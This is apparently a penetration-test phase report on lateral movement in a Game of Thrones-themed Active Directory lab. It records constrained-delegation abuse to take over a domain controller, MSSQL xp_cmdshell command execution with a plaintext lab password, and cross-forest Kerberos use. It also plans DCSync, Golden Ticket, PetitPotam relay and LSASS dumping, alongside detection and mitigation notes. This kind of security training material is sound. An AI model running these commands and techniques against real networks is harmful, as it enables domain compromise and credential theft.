# Phase 4.4 — Lateral Movement

**Date completed:** 2026-06-27.
**Status:** ✅ Complete — 6 evidence records, gap-free numbering.
**Total size:** 627 MB.

## Outcome (we own the north child domain)

| What | Result |
|---|---|
| **Constrained-delegation abuse** | `jon.snow` (with `TRUSTED_TO_AUTH_FOR_DELEGATION`) → S4U2Self+S4U2Proxy → TGS as `Administrator` for `CIFS/winterfell.north.sevenkingdoms.local` → **Pwn3d on WINTERFELL (north DC)** with RW on `ADMIN$/C$/NETLOGON/SYSVOL`. |
| **MSSQL pivot** | `jon.snow` is sysadmin on `CASTELBLACK`'s MSSQL 2019 → xp_cmdshell runs as `north\sql_svc` → arbitrary commands on castelblack. |
| **Cross-forest Kerberos** | `brandon.stark`'s north TGT authenticated to `meereen.essos.local` (essos forest DC) via inter-realm referral — confirms the bi-directional forest trust is exploitable. |
| **Remote-exec probe (baseline)** | All 3 cracked accounts (brandon, jon, missandei) can auth to SMB on every host but none are local admin anywhere — establishes that escalation was required. |
| **TGS custom-wordlist crack** | 0 additional cracks. sansa.stark / both sql_svc passwords are outside common dictionaries; deferred to creative password derivation in 4.5 (DCSync, password policy mining). |

## Cumulative findings (F-23 …)

| FID | Finding | Where | Severity |
|---|---|---|---|
| F-23 | Constrained delegation with TRUSTED_TO_AUTH_FOR_DELEGATION (T2A4D) flag — Protocol Transition allowed | `jon.snow` in north.sevenkingdoms.local | **Critical** (any compromised account that delegates to a sensitive SPN → impersonate any non-sensitive user to that service) |
| F-24 | Delegation target is the DC itself | `jon.snow` → `CIFS/winterfell` (which is the north DC) | **Critical** — produces direct child-DC compromise from one user cred |
| F-25 | MSSQL sysadmin granted to a domain user | `jon.snow` is sysadmin on CASTELBLACK MSSQL | **Critical** (xp_cmdshell → code exec as `north\sql_svc`) |
| F-26 | MSSQL accepting NTLM with no signing | CASTELBLACK + BRAAVOS (`EncryptionReq:False`) | Medium (vulnerable to relay, downgrade) |
| F-27 | Bi-directional forest trust enables Kerberos referral cross-realm auth without re-auth | sevenkingdoms.local ↔ essos.local | Medium (large blast radius once any single user is compromised) |

## Evidence index (gap-free)

| ID | Tool | Command (abbreviated) | Result | Status |
|---|---|---|---|---|
| 4.4.01 | NetExec (helper `exec_probe.sh`) | `nxc smb 192.168.56.0/24 -u <each cred>` x3 | 15 rows of `(auth ok, no admin)` — none are local admin anywhere. | ✅ |
| 4.4.02 | impacket-getST + NetExec (helper `delegation_abuse.sh`) | S4U2Self+S4U2Proxy as Administrator → `CIFS/winterfell.north.sevenkingdoms.local`; then `nxc smb --use-kcache --shares` | **WINTERFELL Pwn3d!** Full RW on `ADMIN$ C$ NETLOGON SYSVOL`. | ✅ |
| 4.4.03 | NetExec (helper `mssql_probe.sh`) | `nxc mssql` against CASTELBLACK + BRAAVOS x 3 creds | `jon.snow → CASTELBLACK (Pwn3d!)`; the other 5 combos auth without admin. | ✅ |
| 4.4.04 | NetExec mssql -x | `nxc mssql 192.168.56.22 -u jon.snow -p iknownothing -d north.* -x 'whoami && hostname && systeminfo'` | Executed `xp_cmdshell` → output `north\sql_svc / castelblack / Windows Server 2019 Datacenter Evaluation`. | ✅ |
| 4.4.05 | impacket-getTGT + NetExec --use-kcache -k | north TGT → `nxc smb meereen.essos.local --use-kcache -k --shares` | `NORTH.SEVENKINGDOMS.LOCAL\brandon.stark from ccache` — Kerberos cross-realm auth confirmed; share enumeration on essos DC succeeded. | ✅ |
| 4.4.06 | hashcat -m 19700 / -m 13100 + custom wordlist | `_wordlists/goad_passwords.txt` (63 GoT/SQL-themed entries) against the 4 TGS hashes | 0 new cracks. Only the previously-cracked `jon.snow → iknownothing` remains. | ✅ |

## Detection / Defense notes

| Technique | Detection | Mitigation |
|---|---|---|
| S4U2Self + S4U2Proxy abuse | Event **4769** on the KDC with `Account Information: Account Name = jon.snow` and `Service Information: Service Name = CIFS/winterfell` — burst pattern within seconds; also S-Field bit on the ticket indicating Protocol Transition | Remove `TrustedForDelegation` and `TrustedToAuthForDelegation` from any account that doesn't strictly need it; require sensitive accounts to be members of "Protected Users" or marked "Account is sensitive and cannot be delegated"; prefer Resource-Based Constrained Delegation managed at the resource end |
| MSSQL xp_cmdshell exec | SQL audit events for `EXECUTE` on `xp_cmdshell`; Windows 4688 with SQL service account spawning `cmd.exe` / `whoami.exe` | Set `xp_cmdshell` server-config to disabled; do not grant sysadmin to non-DBA accounts; minimum-privilege the SQL service account |
| Cross-realm Kerberos referral | Event **4769** with `Service Name = krbtgt/<foreign-realm>` (the inter-realm TGT request); a sudden burst on the trusting DC | Restrict outbound trust to required realms; enable SID-filtering on the trust; monitor inter-realm TGT issuance volumes |

## Re-records performed (per the rule)

- **4.4.01** — first attempt used an inline `for cred in ...; do u=$(echo $cred | cut ...); ...` directly as the recorded command. `$()` inside the orchestrator's double-quoted bash arg got evaluated at invocation time, the test konsole received a mangled cmd, and gsr captured my own Claude conversation konsole instead. Refactored the technique into `_helpers/exec_probe.sh` and re-recorded with `bash <script>` as the short typed command. Old broken take overwritten.
- **4.4.05** — first attempt passed `-target-domain essos.local` to `impacket-getST`, which doesn't accept that flag (cross-realm is automatic via referral). Re-recorded with the right approach: get TGT in north, then use `nxc smb --use-kcache -k` against essos targets to demonstrate the referral chain working end-to-end.

## Pipeline observation in this phase

When recording very complex one-liner commands, **always wrap them in `_helpers/<name>.sh` and record `bash <helper>` as the short typed command.** That sidesteps both:
- bash quoting confusion at orchestrator-call time (the 4.4.01 bug), and
- typewriter typing a 300+ character command for 30+ seconds of dead recording time.

## Loot delta

- New cred-equivalent (no plaintext, but full access path): jon.snow's `TRUSTED_TO_AUTH_FOR_DELEGATION` → ANY user as Administrator on WINTERFELL.
- Effective code execution on CASTELBLACK as `north\sql_svc` via xp_cmdshell.
- Both will be exploited in 4.5 (Domain Dominance) to obtain Domain Admin via DCSync from WINTERFELL.

## Deferred to 4.5 / 4.6

- **DCSync from WINTERFELL** — with our Administrator access there, run `impacket-secretsdump -k` to pull NTLM hashes for `krbtgt`, every user, every machine account. Combined with the trust, this should give parent-forest TGT issuance via Golden Ticket.
- **CASTELBLACK SYSTEM escalation** — pivot from `xp_cmdshell` to local SYSTEM (token theft, JuicyPotato-style), then dump LSASS for cached creds.
- **ESC8 chain (continuing from 4.3)** — coerce KINGSLANDING (forest root DC) authentication via PetitPotam, relay to AD CS Web Enrollment over HTTP, obtain a DC certificate, Pass-the-Cert → forest-root Domain Admin.
- **Re-attack sql_svc cracking** — once we DCSync, we'll have sql_svc's NTLM hash directly; no need to crack the TGS.

## Phase artifacts

```
4.4_lateral-movement/
├── MANIFEST.md
├── _helpers/        exec_probe.sh, delegation_abuse.sh, mssql_probe.sh
├── _wordlists/      goad_passwords.txt (63 GoT/SQL entries)
├── videos/   VID_4.4_{01..06}_<slug>.mp4   (HEVC 1080p30 CBR 40 Mbps, adaptive font, trimmed −0.5s)
├── images/   IMG_4.4_{01..06}_<slug>{a,b}.png
└── logs/     LOG_4.4_{01..06}_<slug>.txt
```
